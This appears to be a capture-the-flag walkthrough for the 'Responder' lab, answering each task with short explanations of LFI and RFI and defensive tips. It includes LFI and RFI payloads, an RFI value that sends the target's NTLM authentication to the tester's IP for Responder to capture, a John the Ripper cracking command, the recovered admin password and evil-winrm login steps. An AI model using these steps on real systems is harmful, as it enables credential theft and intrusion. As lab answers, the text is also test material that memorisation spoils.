# responder

Task 1**Hint**

When visiting the web service using the IP address, what is the domain that we are being redirected to?

unika.htb 

> “Firefox can’t establish a connection to  the server at unika.htb “maybe you encountered .
> 

<aside>
💡

for this situation,you need to : { sudo nano /etc/hosts } or {echo “<IP> <HOSTS>” | sudo tee -a  /etc/hosts}

</aside>

Task 2**Hint**

Which scripting language is being used on the server to generate webpages?

php 

> to know what scripting language is being used on the server you can use what you love .For instance I use <$Wappalyzer$> and `<`$nmap$`>`
> 

<aside>
💡

Wappalyzer is a browser extension and online tool that identifies technologies a website appears to use—such as its CMS, JavaScript frameworks, analytics tools, and sometimes server-side languages like PHP. It infers this from clues in the site’s code and responses, so its results aren’t always definitive.

</aside>

Task 3Hint
What is the name of the URL parameter which is used to load different language versions of the webpage?

page 

> when you change the web language while can see the `?page=chinese.html`
> 

<aside>
💡

**RFI/LFI** are file-inclusion vulnerabilities:

- **LFI (Local File Inclusion):** An attacker makes an application include a file that’s already on the server—sometimes by manipulating a parameter or using path traversal.
- **RFI (Remote File Inclusion):** An attacker makes the application include a file hosted elsewhere. In PHP, this generally requires remote URL inclusion to be enabled.

In your notes, the `page` parameter loads language pages such as `chinese.html`, which could be worth checking for file inclusion—but the parameter alone doesn’t prove a vulnerability. The risk depends on how the server handles its value.[[1]](responder%203ffe795ef0da80f1af04e256b6fa9f0d.md)

**Defensive approach:** map allowed language choices to fixed filenames rather than passing user input directly to file-inclusion functions.

</aside>

Task 4Hint
Which of the following values for the page parameter would be an example of exploiting a Local File Include (LFI) vulnerability: "french.html", "[//10.10.14.6/somefile](https://10.10.14.6/somefile)", "../../../../../../../../windows/system32/drivers/etc/hosts", "mimikatz.exe"

../../../../../../../../windows/system32/drivers/etc/hosts

<aside>
💡

**Local File Inclusion (LFI)** happens when a web application uses user-controlled input to select or include a file from the server’s own filesystem.

Typical characteristics:

- A request parameter influences which file the application loads.
- The application may expose local files if it doesn’t restrict or validate that input.
- Impact can include disclosure of configuration files, source code, or other sensitive data; in some circumstances, the flaw can contribute to further compromise.
- LFI is different from **Remote File Inclusion (RFI)**, which involves including a file from an external location.

A parameter that chooses a language page is **not automatically vulnerable**—the risk depends on how the server validates and uses its value. To prevent LFI, map user choices to a fixed allowlist of filenames, avoid passing raw input to file-inclusion functions, and run the application with minimal filesystem permissions.

</aside>

Task 5Hint
Which of the following values for the page parameter would be an example of exploiting a Remote File Include (RFI) vulnerability: "french.html", "[//10.10.14.6/somefile](https://10.10.14.6/somefile)", "./../../../../../../../windows/system32/drivers/etc/hosts", "mimikatz.exe”

[//10.10.14.6/somefile](https://10.10.14.6/somefile)

<aside>
💡

**Remote File Inclusion (RFI)** is a vulnerability where a web application uses user-controlled input to load a file from a remote location.

Common features:

- A request value influences which file or resource the application loads.
- The source is remote, unlike **LFI**, which targets files on the server’s own filesystem.
- If unsafe remote inclusion is enabled, the impact may include exposing data or executing remotely hosted code, depending on the application and server configuration.
- A parameter accepting a URL does **not** by itself prove RFI; the application must handle that input unsafely.

**Prevention:** use a strict allowlist of permitted files, avoid including files based on raw user input, disable remote inclusion where possible, and limit the application’s privileges.

</aside>

Task 6Hint
What does NTLM stand for?

New Technology Lan Manager

<aside>
💡

**NTLM** stands for **NT LAN Manager** (often expanded as “New Technology LAN Manager”). It’s a Microsoft authentication protocol that lets a user prove their identity to a computer or server without sending their password directly over the network.

NTLM is an older protocol. Windows environments generally prefer **Kerberos**, while NTLM may still be used for compatibility. NTLM has known security weaknesses, so organizations typically restrict it where possible.

</aside>

Task 7Hint
Which flag do we use in the Responder utility to specify the network interface?

-I 

> sudo responder -I tun0
> 

<aside>
💡

?page=frech.html   >   ?page=//<tun0 IP>/somefile

</aside>

<aside>
💡

when finish will get the hash and user_name                                                                                         so “echo “<hash>” > hash.txt

</aside>

Task 8Hint
There are several tools that take a NetNTLMv2 challenge/response and try millions of passwords to see if any of them generate the same response. One such tool is often referred to as john, but the full name is what?.

John The Ripper

Task 9Hint
What is the password for the administrator user?

badminton 

> use john the ripper
> 

<aside>
💡

john  -w /usr/share/wordlists/rockyou.txt  hash.txt

</aside>

Task 10Hint
We'll use a Windows service (i.e. running on the box) to remotely access the Responder machine using the password we recovered. What port TCP does it listen on?

5985

<aside>
💡

nmap -sV -sC -Pn <target IP>

</aside>

Task 11Hint
On which user's desktop is the flag located?

mike

> evil-winrm -i<targetIP> -u<username> -p<password
> 

---

<u>`now you will get the flag`</u> 

<aside>
💡

to get the flag you need <cd ../../ > AFTER THIS <LS> THAN <CD /USERS/MIKE> <LS> <CD /USERS/MIKE/DESKTOP>  <LS>  <CAT FLAG.TXT>

</aside>